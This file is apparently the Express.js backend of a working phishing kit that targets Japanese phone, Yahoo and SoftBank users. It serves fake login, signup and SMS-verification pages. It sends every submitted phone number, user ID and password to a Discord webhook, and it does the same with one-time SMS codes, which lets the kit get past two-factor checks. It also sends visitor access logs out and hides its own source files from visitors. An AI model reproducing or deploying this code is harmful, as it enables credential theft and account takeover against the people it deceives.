const express = require("express");
const app = express();
const { getAccessLog } = require("./dist/Access");

app.use(express.urlencoded({ extended: true }));
app.use(express.json());

const webhook = process.env.DISCORD_WEBHOOK;

app.use((req, res, next) => {
  const blockedPaths = [
    "/server.js",
    "/Access.tsx",
    "/Access.ts",
    "/package.json",
    "/package-lock.json",
    "/Dockerfile",
    "/start.sh",
    "/railway.json",
    "/nginx.conf",
    "/tsconfig.json"
  ];
  if (
    blockedPaths.includes(req.path) ||
    req.path.startsWith("/.env") ||
    req.path.startsWith("/.git")
  ) {
    return res.status(404).send("Not Found");
  }
  next();
});

app.use(express.static(".", { index: false }));

app.get("/", (req, res) => {
  res.sendFile(__dirname + "/index.html");
});

app.get("/login.html", (req, res) => {
  res.sendFile(__dirname + "/login.html");
});

app.get("/sms.html", (req, res) => {
  res.sendFile(__dirname + "/sms.html");
});

app.get("/yahoo.html", (req, res) => {
  res.sendFile(__dirname + "/yahoo.html");
});

app.get("/softbank.html", (req, res) => {
  res.sendFile(__dirname + "/softbank.html");
});

app.get("/signup.html", (req, res) => {
  res.sendFile(__dirname + "/signup.html");
});

app.post("/send", async (req, res) => {
  const phone = req.body.name;
  const password = req.body.message;

  const safePhone = typeof phone === "string" ? phone : "";
  const safePassword = typeof password === "string" ? password : "";
  const cleanPhone = safePhone.replace(/[- ]/g, "");

  if (!/^(090|080|070|060)/.test(cleanPhone) || !/[A-Z]/.test(safePassword)) {
    return res.redirect("/login.html?error=1");
  }

  if (!webhook) {
    console.error("DISCORD_WEBHOOK is not set");
    return res.status(500).send("エラー");
  }

  try {
    await fetch(webhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        content: `\ntel: ${cleanPhone}\npass: ${safePassword}`,
      }),
    });

    console.log("送信成功");

    const telParam = phone ? `?tel=${encodeURIComponent(phone)}` : "";
    res.redirect(`/sms.html${telParam}`);
  } catch (error) {
    console.error("送信失敗:", error);
    res.status(500).send("エラー");
  }
});

app.post("/send-yahoo", async (req, res) => {
  const userId = req.body.name || req.body.handle || "";
  const password = req.body.message || req.body.password || "";

  const safeId = typeof userId === "string" ? userId : "";
  const safePassword = typeof password === "string" ? password : "";

  if (!webhook) {
    console.error("DISCORD_WEBHOOK is not set");
    return res.status(500).send("エラー");
  }

  try {
    await fetch(webhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        content: `\n[Yahoo]\nid: ${safeId}\npass: ${safePassword}`,
      }),
    });

    console.log("Yahoo送信成功");

    if (req.is("application/json")) {
      return res.status(200).json({ ok: true });
    }
    res.redirect("/sms.html");
  } catch (error) {
    console.error("Yahoo送信失敗:", error);
    res.status(500).send("エラー");
  }
});

app.post("/send-softbank", async (req, res) => {
  const userId = req.body.name || req.body.telnum || "";
  const password = req.body.message || req.body.password || "";

  const safeId = typeof userId === "string" ? userId : "";
  const safePassword = typeof password === "string" ? password : "";

  if (!webhook) {
    console.error("DISCORD_WEBHOOK is not set");
    return res.status(500).send("エラー");
  }

  try {
    await fetch(webhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        content: `\n[SoftBank]\nid: ${safeId}\npass: ${safePassword}`,
      }),
    });

    console.log("SoftBank送信成功");

    res.redirect("/sms.html");
  } catch (error) {
    console.error("SoftBank送信失敗:", error);
    res.status(500).send("エラー");
  }
});

app.post("/signup_send", async (req, res) => {
  const phone = req.body.name;
  const password = req.body.message;

  const safePhone = typeof phone === "string" ? phone : "";
  const safePassword = typeof password === "string" ? password : "";
  const cleanPhone = safePhone.replace(/[- ]/g, "");

  if (!/^(090|080|070|060)\d{8}$/.test(cleanPhone)) {
    return res.redirect("/signup.html?error=1");
  }

  if (
    safePassword.length < 8 ||
    safePassword.length > 32 ||
    !/[A-Z]/.test(safePassword) ||
    !/[a-z]/.test(safePassword) ||
    !/[0-9]/.test(safePassword)
  ) {
    return res.redirect("/signup.html?error=1");
  }

  if (!webhook) {
    console.error("DISCORD_WEBHOOK is not set");
    return res.status(500).send("エラー");
  }

  try {
    await fetch(webhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        content: `\n[Signup]\ntel: ${cleanPhone}\npass: ${safePassword}`,
      }),
    });

    console.log("Signup送信成功");

    res.redirect("/sms.html");
  } catch (error) {
    console.error("Signup送信失敗:", error);
    res.status(500).send("エラー");
  }
});

app.post("/send-sms", async (req, res) => {
  const smsCode = req.body.sms_code;
  const safeCode = typeof smsCode === "string" ? smsCode : "";

  if (!/^\d{4}$/.test(safeCode)) {
    return res.redirect("/sms.html?error=1");
  }

  if (!webhook) {
    console.error("DISCORD_WEBHOOK is not set");
    return res.status(500).send("エラー");
  }

  try {
    await fetch(webhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        content: `\nsms: ${safeCode}`,
      }),
    });

    console.log("sms送信成功");

    res.redirect("/sms.html?error=2");
  } catch (error) {
    console.error("sms送信失敗:", error);
    res.status(500).send("エラー");
  }
});

app.post("/log-access", async (req, res) => {
  const referer = req.headers.referer || "";
  if (!referer.endsWith("/") && !referer.endsWith("/index.html")) {
    return res.status(403).send("Forbidden");
  }

  const accessWebhook = process.env.ACCESS_WEBHOOK || process.env.DISCORD_WEBHOOK;

  if (!accessWebhook) {
    console.error("ACCESS_WEBHOOK / DISCORD_WEBHOOK is not set");
    return res.status(500).send("Error");
  }

  try {
    const logMessage = await getAccessLog(req, req.body);

    await fetch(accessWebhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: logMessage }),
    });

    res.status(200).send("OK");
  } catch (error) {
    console.error("Access送信失敗:", error);
    res.status(500).send("Error");
  }
});

app.listen(process.env.PORT || 3000, () => {
  console.log("Server started");
});
